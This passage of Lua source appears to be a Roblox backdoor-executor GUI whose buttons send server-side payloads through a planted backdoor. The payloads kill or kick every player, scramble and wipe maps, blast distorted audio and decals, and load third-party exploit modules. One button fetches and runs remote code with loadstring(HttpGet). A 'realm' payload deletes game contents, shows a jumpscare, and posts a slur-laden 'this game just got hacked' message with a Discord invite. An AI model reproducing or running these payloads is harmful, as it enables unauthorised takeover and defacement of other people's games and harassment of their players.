s.SkyboxRt = "http://www.roblox.com/asset/?id=191547660"
s.SkyboxUp = "http://www.roblox.com/asset/?id=191547660"
wait(0.1)
s.SkyboxBk = "http://www.roblox.com/asset/?id=191547668"
s.SkyboxDn = "http://www.roblox.com/asset/?id=191547668"
s.SkyboxFt = "http://www.roblox.com/asset/?id=191547668"
s.SkyboxLf = "http://www.roblox.com/asset/?id=191547668"
s.SkyboxRt = "http://www.roblox.com/asset/?id=191547668"
s.SkyboxUp = "http://www.roblox.com/asset/?id=191547668"
wait(0.1)
s.SkyboxBk = "http://www.roblox.com/asset/?id=191547683"
s.SkyboxDn = "http://www.roblox.com/asset/?id=191547683"
s.SkyboxFt = "http://www.roblox.com/asset/?id=191547683"
s.SkyboxLf = "http://www.roblox.com/asset/?id=191547683"
s.SkyboxRt = "http://www.roblox.com/asset/?id=191547683"
s.SkyboxUp = "http://www.roblox.com/asset/?id=191547683"
wait(0.1)
s.SkyboxBk = "http://www.roblox.com/asset/?id=191547705"
s.SkyboxDn = "http://www.roblox.com/asset/?id=191547705"
s.SkyboxFt = "http://www.roblox.com/asset/?id=191547705"
s.SkyboxLf = "http://www.roblox.com/asset/?id=191547705"
s.SkyboxRt = "http://www.roblox.com/asset/?id=191547705"
s.SkyboxUp = "http://www.roblox.com/asset/?id=191547705"
wait(0.1)
s.SkyboxBk = "http://www.roblox.com/asset/?id=191547715"
s.SkyboxDn = "http://www.roblox.com/asset/?id=191547715"
s.SkyboxFt = "http://www.roblox.com/asset/?id=191547715"
s.SkyboxLf = "http://www.roblox.com/asset/?id=191547715"
s.SkyboxRt = "http://www.roblox.com/asset/?id=191547715"
s.SkyboxUp = "http://www.roblox.com/asset/?id=191547715"
wait(0.1)
s.SkyboxBk = "http://www.roblox.com/asset/?id=191547729"
s.SkyboxDn = "http://www.roblox.com/asset/?id=191547729"
s.SkyboxFt = "http://www.roblox.com/asset/?id=191547729"
s.SkyboxLf = "http://www.roblox.com/asset/?id=191547729"
s.SkyboxRt = "http://www.roblox.com/asset/?id=191547729"
s.SkyboxUp = "http://www.roblox.com/asset/?id=191547729"
wait(0.1)
s.SkyboxBk = "http://www.roblox.com/asset/?id=191547774"
s.SkyboxDn = "http://www.roblox.com/asset/?id=191547774"
s.SkyboxFt = "http://www.roblox.com/asset/?id=191547774"
s.SkyboxLf = "http://www.roblox.com/asset/?id=191547774"
s.SkyboxRt = "http://www.roblox.com/asset/?id=191547774"
s.SkyboxUp = "http://www.roblox.com/asset/?id=191547774"
wait(0.1)
s.SkyboxBk = "http://www.roblox.com/asset/?id=191547806"
s.SkyboxDn = "http://www.roblox.com/asset/?id=191547806"
s.SkyboxFt = "http://www.roblox.com/asset/?id=191547806"
s.SkyboxLf = "http://www.roblox.com/asset/?id=191547806"
s.SkyboxRt = "http://www.roblox.com/asset/?id=191547806"
s.SkyboxUp = "http://www.roblox.com/asset/?id=191547806"
wait(0.1)
s.SkyboxBk = "http://www.roblox.com/asset/?id=191547825"
s.SkyboxDn = "http://www.roblox.com/asset/?id=191547825"
s.SkyboxFt = "http://www.roblox.com/asset/?id=191547825"
s.SkyboxLf = "http://www.roblox.com/asset/?id=191547825"
s.SkyboxRt = "http://www.roblox.com/asset/?id=191547825"
s.SkyboxUp = "http://www.roblox.com/asset/?id=191547825"
wait(0.1)

s.SkyboxBk = "http://www.roblox.com/asset/?id=191547880"
s.SkyboxDn = "http://www.roblox.com/asset/?id=191547880"
s.SkyboxFt = "http://www.roblox.com/asset/?id=191547880"
s.SkyboxLf = "http://www.roblox.com/asset/?id=191547880"
s.SkyboxRt = "http://www.roblox.com/asset/?id=191547880"
s.SkyboxUp = "http://www.roblox.com/asset/?id=191547880"
wait(0.1)
end
]]
runRemote(backdoor, codeText) 
end)
bf('Kill All', function()
local codeText = [[
local Players = game:GetService("Players")
for _, plr in ipairs(Players:GetPlayers()) do
   i=Instance.new("Fire", plr.Character)
   i.Size=19
	i.Heat=22
	if plr.Character and plr.Character:FindFirstChild("Humanoid") then
		local hum = plr.Character.Humanoid
      wait(1) 
      hum.Health = 0
	end
end
]]
runRemote(backdoor, codeText)
end)

bf('Repobilaria Gui', function() 
local codeText = 'require(90815561692196)( "' .. PLAYER_NAME .. '" )'
KK.Text = codeText
runRemote(backdoor, codeText) 
end)

bf('Old Dex', function() 
local codeText = 'require(15827159924).MauDex( "' .. PLAYER_NAME .. '" )'
KK.Text = codeText
runRemote(backdoor, codeText) 
end)

bf('shutdown/kick all', function()
local codeText = [[
for _,plr in ipairs(game.Players:GetPlayers()) do
	pcall(function()
		plr:Kick("oh my dad | Shutdown 143 ")
	end)
end
]]
runRemote(backdoor, codeText) 
end)

bf('Split all', function()
local codeText = [[
for _, v in ipairs(workspace:GetDescendants()) do
    if v:IsA("BasePart") then
        v.CFrame =
            v.CFrame
            * CFrame.new(
                math.random(-8,8),
                math.random(-8,8),
                math.random(-8,8)
            )
            * CFrame.Angles(
                math.rad(math.random(-30,30)),
                math.rad(math.random(-30,30)),
                math.rad(math.random(-30,30))
            )
    end
end
]]
runRemote(backdoor, codeText) 
end)

bf('LazyTown', function() 
local codeText = [[
-- script is not fe only fe at backdoor executor

-- spooky scary skeletons edit

imageOne = "http://www.roblox.com/asset/?id=110240864101518"
local Sound = Instance.new("Sound")
Sound.Parent = workspace
Sound.SoundId = "rbxassetid://104071839019032"
Sound.Volume = 10
Sound.Looped = true
Sound.PlaybackSpeed = 0.1
local DistortionSoundEffect = Instance.new("DistortionSoundEffect")
DistortionSoundEffect.Parent = Sound
DistortionSoundEffect.Level = 0.4
local ee = Instance.new("EqualizerSoundEffect")
ee.Parent = Sound
ee.LowGain = -15
ee.MidGain = 15
ee.HighGain = -15
Sound:Play()
Sky = Instance.new("Sky", game.Lighting)
Sky.SkyboxBk = imageOne
Sky.SkyboxDn = imageOne
Sky.SkyboxFt = imageOne
Sky.SkyboxLf = imageOne
Sky.SkyboxRt = imageOne
Sky.SkyboxUp = imageOne
]]
runRemote(backdoor, codeText) 
end)

bf('Leafy 2016 skybox', function() 
local codeText = [[
game.Lighting:SetMinutesAfterMidnight(9 * 60)

task.wait()

local sky = Instance.new("Sky")
sky.Parent = game.Lighting
sky.Name = "leafcrap"

while true do
sky.SkyboxBk = "http://www.roblox.com/asset/?id=522925530"
sky.SkyboxDn = "http://www.roblox.com/asset/?id=522925530"
sky.SkyboxFt = "http://www.roblox.com/asset/?id=522925530"
sky.SkyboxLf = "http://www.roblox.com/asset/?id=522925530"
sky.SkyboxRt = "http://www.roblox.com/asset/?id=522925530"
sky.SkyboxUp = "http://www.roblox.com/asset/?id=522925530"
task.wait(0.1)
sky.SkyboxBk = "http://www.roblox.com/asset/?id=522925764"
sky.SkyboxDn = "http://www.roblox.com/asset/?id=522925764"
sky.SkyboxFt = "http://www.roblox.com/asset/?id=522925764"
sky.SkyboxLf = "http://www.roblox.com/asset/?id=522925764"
sky.SkyboxRt = "http://www.roblox.com/asset/?id=522925764"
sky.SkyboxUp = "http://www.roblox.com/asset/?id=522925764"
task.wait(0.1)
sky.SkyboxBk = "http://www.roblox.com/asset/?id=522925969"
sky.SkyboxDn = "http://www.roblox.com/asset/?id=522925969"
sky.SkyboxFt = "http://www.roblox.com/asset/?id=522925969"
sky.SkyboxLf = "http://www.roblox.com/asset/?id=522925969"
sky.SkyboxRt = "http://www.roblox.com/asset/?id=522925969"
sky.SkyboxUp = "http://www.roblox.com/asset/?id=522925969"
task.wait(0.1)
sky.SkyboxBk = "http://www.roblox.com/asset/?id=522926455"
sky.SkyboxDn = "http://www.roblox.com/asset/?id=522926455"
sky.SkyboxFt = "http://www.roblox.com/asset/?id=522926455"
sky.SkyboxLf = "http://www.roblox.com/asset/?id=522926455"
sky.SkyboxRt = "http://www.roblox.com/asset/?id=522926455"
sky.SkyboxUp = "http://www.roblox.com/asset/?id=522926455"
task.wait(0.1)
sky.SkyboxBk = "http://www.roblox.com/asset/?id=522926944"
sky.SkyboxDn = "http://www.roblox.com/asset/?id=522926944"
sky.SkyboxFt = "http://www.roblox.com/asset/?id=522926944"
sky.SkyboxLf = "http://www.roblox.com/asset/?id=522926944"
sky.SkyboxRt = "http://www.roblox.com/asset/?id=522926944"
sky.SkyboxUp = "http://www.roblox.com/asset/?id=522926944"
task.wait(0.1)
sky.SkyboxBk = "http://www.roblox.com/asset/?id=522927557"
sky.SkyboxDn = "http://www.roblox.com/asset/?id=522927557"
sky.SkyboxFt = "http://www.roblox.com/asset/?id=522927557"
sky.SkyboxLf = "http://www.roblox.com/asset/?id=522927557"
sky.SkyboxRt = "http://www.roblox.com/asset/?id=522927557"
sky.SkyboxUp = "http://www.roblox.com/asset/?id=522927557"
task.wait(0.1)
sky.SkyboxBk = "http://www.roblox.com/asset/?id=522928983"
sky.SkyboxDn = "http://www.roblox.com/asset/?id=522928983"
sky.SkyboxFt = "http://www.roblox.com/asset/?id=522928983"
sky.SkyboxLf = "http://www.roblox.com/asset/?id=522928983"
sky.SkyboxRt = "http://www.roblox.com/asset/?id=522928983"
sky.SkyboxUp = "http://www.roblox.com/asset/?id=522928983"
task.wait(0.1)
sky.SkyboxBk = "http://www.roblox.com/asset/?id=522931410"
sky.SkyboxDn = "http://www.roblox.com/asset/?id=522931410"
sky.SkyboxFt = "http://www.roblox.com/asset/?id=522931410"
sky.SkyboxLf = "http://www.roblox.com/asset/?id=522931410"
sky.SkyboxRt = "http://www.roblox.com/asset/?id=522931410"
sky.SkyboxUp = "http://www.roblox.com/asset/?id=522931410"
task.wait(0.1)
sky.SkyboxBk = "http://www.roblox.com/asset/?id=522931654"
sky.SkyboxDn = "http://www.roblox.com/asset/?id=522931654"
sky.SkyboxFt = "http://www.roblox.com/asset/?id=522931654"
sky.SkyboxLf = "http://www.roblox.com/asset/?id=522931654"
sky.SkyboxRt = "http://www.roblox.com/asset/?id=522931654"
sky.SkyboxUp = "http://www.roblox.com/asset/?id=522931654"
task.wait(0.1)
sky.SkyboxBk = "http://www.roblox.com/asset/?id=522932368"
sky.SkyboxDn = "http://www.roblox.com/asset/?id=522932368"
sky.SkyboxFt = "http://www.roblox.com/asset/?id=522932368"
sky.SkyboxLf = "http://www.roblox.com/asset/?id=522932368"
sky.SkyboxRt = "http://www.roblox.com/asset/?id=522932368"
sky.SkyboxUp = "http://www.roblox.com/asset/?id=522932368"
task.wait(0.1)
end
]]
runRemote(backdoor, codeText) 
end)

bf('Oh yeah mr.krabs', function() 
local codeText = [[

local de = "rbxassetid://4589402103" or "rbxassetid://549770874" -------- 
local nger = "OHYEAHMRKRAB"
local function makeIT()
local function MADEBYGAVIN(root)
	for _, v in ipairs(root:GetChildren()) do
		if v:IsA("Decal") then
			if v.Texture ~= de then
				v:Destroy()
			end
		elseif v:IsA("BasePart") then
			for _, face in ipairs(Enum.NormalId:GetEnumItems()) do
				local d = Instance.new("Decal")
				d.Texture = de
            d.Name = nger
				d.Face = face
				d.Parent = v
			end
		end
		MADEBYGAVIN(v)
	end
end
MADEBYGAVIN(workspace)

      local sky = Instance.new("Sky")
        sky.Name = nger
        sky.Parent = game:GetService("Lighting")
     sky.SkyboxBk = de
   sky.SkyboxDn = de
    sky.SkyboxFt = de
     sky.SkyboxLf = de
    sky.SkyboxRt = de
      sky.SkyboxUp = de
end
local ohyeah = Instance.new("Sound")
ohyeah.SoundId = "rbxassetid://94377273043824"
ohyeah.Volume = 5
ohyeah.Looped = true
ohyeah.Pitch = 0.12
ohyeah.Name = "OHYEAHMRKRAB"
ohyeah.Parent = workspace
ohyeah:Play()

spawn(function()
wait(2)
makeIT()
end)

wait(34)
for _, v in ipairs(game:GetDescendants()) do
	if v:IsA("Decal") and v.Name == nger then
		v:Destroy()
	end
end
local Lighting = game:GetService("Lighting")
for _, v in ipairs(Lighting:GetChildren()) do
	if v:IsA("Sky") and v.Name == nger then
		v:Destroy()
	end
end

for _, v in ipairs(workspace:GetDescendants()) do
	if v:IsA("Sound") and v.Name == nger then
		v:Destroy()
	end
end
]]
runRemote(backdoor, codeText) 
end)

bf('Anime FOOLS script', function() 
local codeText = [[
for _, v in pairs(game:GetDescendants()) do
    if v:IsA("Sound") then
        v:Stop()
        v:Destroy()
    end
end
local t1 = "http://www.roblox.com/asset/?id=90355832477193"
local t2 = "http://www.roblox.com/asset/?id=90355832477193"
local t3 = "http://www.roblox.com/asset/?id=90355832477193"
local particle = true 

if particle == true then
    local function createRotatingParticle(parent, texture)
        local pe = Instance.new("ParticleEmitter")
        pe.Texture = texture
        pe.Rate = 20
        pe.VelocitySpread = 40
        pe.Parent = parent
    end
    for _, v in ipairs(workspace:GetChildren()) do
        if v:IsA("Part") then
            createRotatingParticle(v, t1)
            createRotatingParticle(v, t2)
            createRotatingParticle(v, t3)
        end
    end
    for _, model in ipairs(workspace:GetChildren()) do
        if model:IsA("Model") then
            for _, part in ipairs(model:GetChildren()) do
                if part:IsA("Part") then
                    createRotatingParticle(part, t1)
                    createRotatingParticle(part, t2)
                    createRotatingParticle(part, t3)
                end
            end
        end
    end
end

s = Instance.new("Sky")
s.Name = "SKY"
s.SkyboxBk = "http://www.roblox.com/asset/?id=125191685382005"
s.SkyboxDn = "http://www.roblox.com/asset/?id=125191685382005"
s.SkyboxFt = "https://www.roblox.com/asset/?id=125191685382005"
s.SkyboxLf = "http://www.roblox.com/asset/?id=125191685382005"
s.SkyboxRt = "http://www.roblox.com/asset/?id=125191685382005"
s.SkyboxUp = "http://www.roblox.com/asset/?id=125191685382005"
s.Parent = game.Lighting

local vol = 7
local pitch = 0.2
local soundId = 85725672572468
local sound = Instance.new("Sound")
sound.Volume = vol
sound.PlaybackSpeed = pitch
sound.Looped = true
sound.SoundId = "rbxassetid://" .. soundId
sound.Parent = game:GetService("SoundService")
local startTime = 0
local endTime = 10
sound.TimePosition = startTime
sound:Play()
task.spawn(function()
      while sound.IsPlaying do
            if sound.TimePosition >= endTime then
                  sound.TimePosition = startTime
            end
            task.wait(0.02)
      end
end)
]]
runRemote(backdoor, codeText) 
end)

bf('Operation Noob Event', function() 
local codeText = 'require(79373686910649).load( "' .. PLAYER_NAME .. '" )'
KK.Text = codeText
runRemote(backdoor, codeText) 
end)

bf('g00byd0lan slide map [F3X][HD ADMIN]', function() 
loadstring(game:HttpGet("https://raw.githubusercontent.com/gavinrgb2/gavindR/main/Hubby%20slide"))()
KK.Text = "--This is A f3x Script"
end)

bf('Epstein Cees 😈', function() 
local codeText = 'require(121687200559828)( "' .. PLAYER_NAME .. '" )'
KK.Text = codeText
runRemote(backdoor, codeText) 
end)

bf('g00by flag', function() 
local codeText = [[
-- Gerçekçi Bayrak ve Müzik Sistemi
-- Karakterin arkasına takılan gerçekçi sallanan bayrak

local Players = game:GetService("Players")
local RunService = game:GetService("RunService")

local player = Players:FindFirstChild("]] .. PLAYER_NAME .. [[")
local character = player.Character or player.CharacterAdded:Wait()
local humanoidRootPart = character:WaitForChild("HumanoidRootPart")

-- Bayrak direği oluştur
local flagPole = Instance.new("Part")
flagPole.Name = "FlagPole"
flagPole.Size = Vector3.new(0.2, 6, 0.2)
flagPole.Color = Color3.fromRGB(100, 70, 50)
flagPole.Material = Enum.Material.Wood
flagPole.CanCollide = false
flagPole.Parent = workspace

-- Direğe yuvarlaklık ekle
local poleMesh = Instance.new("CylinderMesh")
poleMesh.Parent = flagPole

-- Bayrak kumaşı (ana part)
local flag = Instance.new("Part")
flag.Name = "Flag"
flag.Size = Vector3.new(3, 2, 0.05)
flag.Transparency = 0
flag.CanCollide = false
flag.Material = Enum.Material.SmoothPlastic
flag.Parent = workspace

-- Bayrağa resim ekle (ön yüz)
local decalFront = Instance.new("Decal")
decalFront.Texture = "rbxassetid://12285082171"
decalFront.Face = Enum.NormalId.Front
decalFront.Parent = flag

-- Bayrağa resim ekle (arka yüz)
local decalBack = Instance.new("Decal")
decalBack.Texture = "rbxassetid://12285082171"
decalBack.Face = Enum.NormalId.Back
decalBack.Parent = flag

-- Bayrak için SpecialMesh (daha gerçekçi görünüm)
local flagMesh = Instance.new("BlockMesh")
flagMesh.Scale = Vector3.new(1, 1, 0.1)
flagMesh.Parent = flag

-- Direği karaktere bağla
local weld = Instance.new("Weld")
weld.Part0 = humanoidRootPart
weld.Part1 = flagPole
weld.C0 = CFrame.new(0, 0, 0.8) * CFrame.Angles(0, 0, 0)
weld.Parent = flagPole

-- Bayrağı direğe bağla (esnek bağlantı)
local flagWeld = Instance.new("Weld")
flagWeld.Part0 = flagPole
flagWeld.Part1 = flag
flagWeld.C0 = CFrame.new(1.5, 2.5, 0)
flagWeld.Parent = flag

-- Müzik ekle
local music = Instance.new("Sound")
music.SoundId = "rbxassetid://1837258874"
music.Volume = 1
music.Looped = true
music.Parent = flagPole
music:Play()

-- Bayrak sallanma animasyonu
local time = 0
RunService.Heartbeat:Connect(function(deltaTime)
    time = time + deltaTime
    
    -- Bayrak sallantısı (gerçekçi dalga efekti)
    local wave1 = math.sin(time * 3) * 0.15
    local wave2 = math.sin(time * 4 + 1) * 0.1
    local wave3 = math.cos(time * 2.5) * 0.08
    
    -- Bayrağı direğe göre animasyon yap
    flagWeld.C0 = CFrame.new(1.5, 2.5, 0) 
        * CFrame.Angles(wave1, wave3, wave2)
    
    -- Bayrak mesh'ini deforme et (rüzgar efekti)
    flagMesh.Scale = Vector3.new(
        1 + math.sin(time * 2) * 0.05,
        1 + math.cos(time * 2.3) * 0.03,
        0.1
    )
end)

-- Karakter değiştiğinde yeni karaktere bağla
player.CharacterAdded:Connect(function(newCharacter)
    character = newCharacter
    humanoidRootPart = character:WaitForChild("HumanoidRootPart")
    
    -- Direği yeni karaktere bağla
    weld.Part0 = humanoidRootPart
    
    -- Müziği yeni karaktere taşı
    music.Parent = humanoidRootPart
    if not music.Playing then
        music:Play()
    end
end)

-- Temizlik
player.CharacterRemoving:Connect(function()
    if flagPole then
        flagPole:Destroy()
    end
    if flag then
        flag:Destroy()
    end
end)

----print("Gerçekçi bayrak ve müzik sistemi aktif! 🎵🚩")
]]
runRemote(backdoor, codeText) 
end)
bf('Anonymous harkinian', function() 
local codeText = [=[
for i, v in pairs(game.Players:GetChildren()) do
emit = Instance.new("ParticleEmitter")
emit.Parent = v.Character.Torso
emit.Texture = "http://www.roblox.com/asset/?id=127476787"
emit.VelocitySpread = 50
end

s = Instance.new("Sound")
s.Parent = game.Workspace["KohlsAdminV3"].Package.SoundServicEEDDfitler
s.Name = "Notifications"
s.SoundId = "rbxassetid://1837371778"
s.Looped = true
s.Volume = 4
wait(.2)
s.Playing = true
]=]
runRemote(backdoor, codeText) 
end)
bf('thomas the dank engine', function()
local codeText = [[
-- ty krystalburger
-- Thomas The Dank Engine

local Players = game:GetService("Players")
local p = Players:FindFirstChild("]] .. PLAYER_NAME .. [["). Character

local weld = Instance.new("Weld",p.Humanoid.Torso)
weld.Part0 = p.Humanoid.Torso

local train = Instance.new("Part",p.Humanoid.Torso)
train.Anchored = true
train.CanCollide = false
train.Size = Vector3.new(3,2,6)
train.CustomPhysicalProperties = PhysicalProperties.new(0,0,0,0,0)
weld.Part1 = train
weld.C1 = CFrame.new(0,0,0) * CFrame.Angles(0,math.rad(180),0)
train.Anchored = false
local TrainMesh = Instance.new("SpecialMesh",train)
TrainMesh.MeshType = Enum.MeshType.FileMesh
TrainMesh.Scale = Vector3.new(0.020,0.020,0.015)
TrainMesh.MeshId = "rbxassetid://431017802"
TrainMesh.TextureId = "rbxassetid://431017809"


local weld2 = Instance.new("Weld",p.Humanoid.Torso)
weld2.Part0 = p.Humanoid.Torso
local Smoke = Instance.new("Part",p.Humanoid.Torso)
Smoke.Anchored = true
Smoke.CanCollide = false
Smoke.Size = Vector3.new(1,1,1)
Smoke.CustomPhysicalProperties = PhysicalProperties.new(0,0,0,0,0)
weld2.Part1 = Smoke
weld2.C1 = CFrame.new(0,-4,3.5)-- * CFrame.Angles(0,math.rad(180),0)
Smoke.Anchored = false
Smoke.Transparency = 1;

local Particle = Instance.new("ParticleEmitter",Smoke)
Particle.Rate = 50;
Particle.Speed = NumberRange.new(30,60);
Particle.VelocitySpread = 4;
Particle.Texture = "rbxassetid://133619974"

local Light = Instance.new("SpotLight",train)
Light.Angle = 45;
Light.Brightness = 100;
Light.Face = Enum.NormalId.Back;
Light.Range = 30;

p.Humanoid.WalkSpeed = 20;


for i,v in pairs(p:GetChildren()) do
	if v:IsA("BasePart") then
		v.Transparency = 1;
	elseif v:IsA("Accessory") then
		v:Destroy()
	end
end

local function SFX(id,parent)
	local s = Instance.new("Sound",parent)
	s.SoundId = "rbxassetid://"..id
	s.Volume = 1
	s:Play()
	s.Ended:Connect(function()
		s:Destroy()
	end)
end
train.Touched:Connect(function(hit)
	local hum = hit.Parent:FindFirstChildOfClass("Humanoid")
	if hum and hum.Health > 0 then
		hum.Health = 0
		SFX(475073913,hit.Parent)
	end
end)
local sound   = Instance.new("Sound")
sound.SoundId = "http://www.roblox.com/asset/?id=79788632076386" --Change the last numbers of the link to the id of your audio.
sound.Parent  = train
sound.Volume  = 10
sound.PlaybackSpeed = 0.25

local sound2   = Instance.new("Sound")
sound2.SoundId = "http://www.roblox.com/asset/?id=107660749733264" --Change the last numbers of the link to the id of your audio.
sound2.Parent  = train
sound2.Volume  = 10
sound2.PlaybackSpeed = 0.25

local sound3   = Instance.new("Sound")
sound3.SoundId = "http://www.roblox.com/asset/?id=98802358376046" --Change the last numbers of the link to the id of your audio.
sound3.Parent  = train
sound3.Volume  = 10
sound3.PlaybackSpeed = 0.25

local sound4   = Instance.new("Sound")
sound4.SoundId = "http://www.roblox.com/asset/?id=89302871319708" --Change the last numbers of the link to the id of your audio.
sound4.Parent  = train
sound4.Volume  = 10
sound4.PlaybackSpeed = 0.25

local sound5   = Instance.new("Sound")
sound5.SoundId = "http://www.roblox.com/asset/?id=130995785939526" --Change the last numbers of the link to the id of your audio.
sound5.Parent  = train
sound5.Volume  = 10
sound5.PlaybackSpeed = 0.25

local sounds = {sound, sound2, sound3, sound4, sound5}

for _, s in ipairs(sounds) do
	local d = Instance.new("DistortionSoundEffect")
	d.Level = 0.95
	d.Parent = s

	local e = Instance.new("EqualizerSoundEffect")
	e.HighGain = -100
	e.LowGain = 10
	e.MidGain = -5
	e.Priority = 0
	e.Parent = s
end

sound.Ended:Connect(function()
	sound2:Play()
end)
sound2.Ended:Connect(function()
	sound3:Play()
end)
sound3.Ended:Connect(function()
	sound4:Play()
end)
sound4.Ended:Connect(function()
	sound5:Play()
end)
sound5.Ended:Connect(function()
	sound:Play()
end)

sound:Play()
p.Humanoid.MaxHealth = math.huge 
p.Humanoid.Health = math.huge
p.Humanoid.WalkSpeed = 100
]]
runRemote(backdoor, codeText) 
end)

bf('Serverside Gui', function() 
local codeText = 'require(6896725229).ok( "' .. PLAYER_NAME .. '" )'
KK.Text = codeText
runRemote(backdoor, codeText) 
end)

bf('roxploit v7', function() 
local codeText = 'require(134958109300011):roxploit( "' .. PLAYER_NAME .. '" )'
KK.Text = codeText
runRemote(backdoor, codeText) 
end)

bf('gavindR realm', function()
local codeText = [===[
local Players = game:GetService("Players")
local Lighting = game:GetService("Lighting")
local StarterGui = game:GetService("StarterGui")
local RS = game:GetService("ReplicatedStorage")

for _, s in ipairs(game:GetDescendants()) do
	if s:IsA("Sound") then
		s:Stop()
		task.wait(0.01)
		s.Parent = nil
		task.wait(0.01)
		s:Destroy()
	end
end

for _, obj in ipairs(workspace:GetChildren()) do
	if not Players:GetPlayerFromCharacter(obj)
		and obj.Name ~= "Camera"
		and obj.Name ~= "Terrain" then
		obj:Destroy()
	end
end

for _, obj in ipairs(Lighting:GetChildren()) do
	obj:Destroy()
end

for _, obj in ipairs(workspace.Terrain:GetChildren()) do
	obj:Destroy()
end

workspace.Terrain:Clear()

for _, plr in ipairs(Players:GetPlayers()) do
	local pg = plr:FindFirstChild("PlayerGui")
	if pg then
		for _, gui in ipairs(pg:GetChildren()) do
			if gui.Name ~= "TouchGui" then
				gui:Destroy()
			end
		end
	end
end

for _, gui in ipairs(StarterGui:GetChildren()) do
	gui:Destroy()
end
RS:ClearAllChildren()

local function screamer(plr)
	local playerGui = plr:WaitForChild("PlayerGui")
	local ScreenGui = Instance.new("ScreenGui")
	ScreenGui.Name = "Screamer"
	ScreenGui.IgnoreGuiInset = true
	ScreenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
	ScreenGui.ResetOnSpawn = false
	ScreenGui.Parent = playerGui

	-- ImageButton (background)
	local ImageButton = Instance.new("ImageButton")
	ImageButton.Parent = ScreenGui
	ImageButton.BorderSizePixel = 0
	ImageButton.BackgroundTransparency = 1
	ImageButton.Image = "rbxassetid://113665607881195"
	ImageButton.Size = UDim2.new(1,0,1,0)

	-- Frame
	local Frame = Instance.new("Frame")
	Frame.Parent = ImageButton
	Frame.BorderSizePixel = 0
	Frame.BackgroundColor3 = Color3.fromRGB(63,63,63)
	Frame.Size = UDim2.new(0,272,0,110)
	Frame.Position = UDim2.new(0, 3, 1, -113) 
	Instance.new("UICorner", Frame)

	-- Title
	local Title = Instance.new("TextLabel")
	Title.Parent = Frame
	Title.TextScaled = true
	Title.TextColor3 = Color3.new(1,1,1)
	Title.Font = Enum.Font.SourceSans
   Title.BackgroundColor3 = Color3.fromRGB(63,63,63)
	Title.Size = UDim2.new(1,-90,0,30)
	Title.Position = UDim2.new(0,0,0,-30)
	Title.Text = "Loading..."
   Instance.new("UICorner", Title)
	local MainText = Instance.new("TextLabel")
	MainText.Parent = Frame
	MainText.BackgroundTransparency = 1
	MainText.TextScaled = true
	MainText.TextColor3 = Color3.new(1,1,1)
	MainText.Font = Enum.Font.SourceSans
	MainText.Size = UDim2.new(1,-10,0,26)
	MainText.Position = UDim2.new(0,5,0,5)
	MainText.Text = "Joining GavindR realm"

	-- Sub text
	local SubText = Instance.new("TextLabel")
	SubText.Parent = Frame
	SubText.BackgroundTransparency = 1
	SubText.TextScaled = true
	SubText.TextColor3 = Color3.new(1,1,1)
	SubText.Font = Enum.Font.SourceSans
	SubText.Size = UDim2.new(1,-10,0,16)
	SubText.Position = UDim2.new(0,5,0,34)
	SubText.Text = "A place of a pure homeless joy"

	-- Loading bar
	local Bar = Instance.new("Frame")
	Bar.Parent = Frame
	Bar.BorderSizePixel = 0
	Bar.BackgroundColor3 = Color3.fromRGB(0,0,0)
	Bar.Size = UDim2.new(0,236,0,10)
	Bar.Position = UDim2.new(0,18,0,70)
	Instance.new("UICorner", Bar).CornerRadius = UDim.new(0,99)

	-- Percent
	local Percent = Instance.new("TextLabel")
	Percent.Parent = Frame
	Percent.BackgroundTransparency = 1
	Percent.TextColor3 = Color3.new(1,1,1)
   Percent.TextScaled = true
	Percent.Font = Enum.Font.SourceSans
	Percent.Size = UDim2.new(0,70,0,20)
	Percent.Position = UDim2.new(0.5,-35,0,85)
	Percent.Text = "0%"

	-- Sound
	local s = Instance.new("Sound")
	s.SoundId = "rbxassetid://9069609200"
	s.Volume = 10
	s.Parent = ScreenGui
	Instance.new("DistortionSoundEffect", s).Level = 0.9
	s:Play()

      Bar.BackgroundColor3 = Color3.fromRGB(0,170,210)
   for i =1,100 do
		Percent.Text = i .. "%"
		task.wait(0.02)
	end

	-- JUMPSCARE HOLD
	task.wait(7.9)
	ScreenGui:Destroy() 
end

for _, plr in ipairs(Players:GetPlayers()) do
	task.spawn(screamer, plr)
end

Players.PlayerAdded:Connect(function(plr)
	screamer(plr)
end)

for _, player in ipairs(Players:GetPlayers()) do
   player.CameraMode = Enum.CameraMode.LockFirstPerson
   player.Character.Humanoid.Health = 0
end

Players.PlayerAdded:Connect(function(player)
	player.CameraMode = Enum.CameraMode.LockFirstPerson
	player.CharacterAdded:Connect(function()
		player.CameraMode = Enum.CameraMode.LockFirstPerson
	end)
end)

local baseplate = Instance.new("Part")
baseplate.Size = Vector3.new(1000,15,1000)
baseplate.Anchored = true
baseplate.Color = Color3.fromRGB(110,110,112)
baseplate.Name = "lkkk"
baseplate.Parent = workspace

local h = Instance.new("SpawnLocation")
h.Anchored = true
h.Transparency = 1
h.Size = Vector3.new(8,1,8)
h.Position = Vector3.new(0,7,-20)
h.Parent = workspace

local d = Instance.new("Decal")
d.Texture = "rbxassetid://113665607881195"
d.Face = Enum.NormalId.Top
d.Parent = h

local board = Instance.new("Part")
board.Anchored = true
board.Transparency = 1
board.Size = Vector3.new(19.889999389648438, 12.5, 1)
board.Position = Vector3.new(-32,13,0)
board.Parent = workspace

local gui = Instance.new("SurfaceGui", board)
gui.Face = Enum.NormalId.Front

local txt = Instance.new("TextLabel", gui)
txt.Size = UDim2.new(1,0,0.5,0)
txt.BackgroundTransparency = 1
txt.TextScaled = true
txt.TextStrokeTransparency = 0
txt.TextColor3 = Color3.new(1,1,1)
txt.Text = [[
THE GAVINDR'S REALM BY TEAM gavindR, join. https://discord.gg/GS6KcZ3db
]]
local txt = Instance.new("TextLabel", gui)
txt.Size = UDim2.new(1,0,0.5,0)
txt.Position = UDim2.new(0,0,0.5,0)
txt.BackgroundTransparency = 1
txt.TextScaled = true
txt.TextStrokeTransparency = 0
txt.TextColor3 = Color3.new(1,1,1)
txt.Text = [=[
whats up faggot this game just got hacked i guess enjoy your little tour
]=]
local skyId = "rbxassetid://113665607881195"
local sky = Instance.new("Sky", Lighting)
sky.SkyboxBk = skyId
sky.SkyboxDn = skyId
sky.SkyboxFt = skyId
sky.SkyboxLf = skyId
sky.SkyboxRt = skyId
sky.SkyboxUp = skyId

local h = Instance.new("Part")
h.Anchored = true
h.Transparency = 0
h.Size = Vector3.new(17,0.3,27)
h.Position = Vector3.new(0,8,20)
h.Parent = workspace

local d = Instance.new("Decal")
d.Texture = "rbxassetid://290658294"
d.Face = Enum.NormalId.Top
d.Parent = h

local yh = Instance.new("Part")
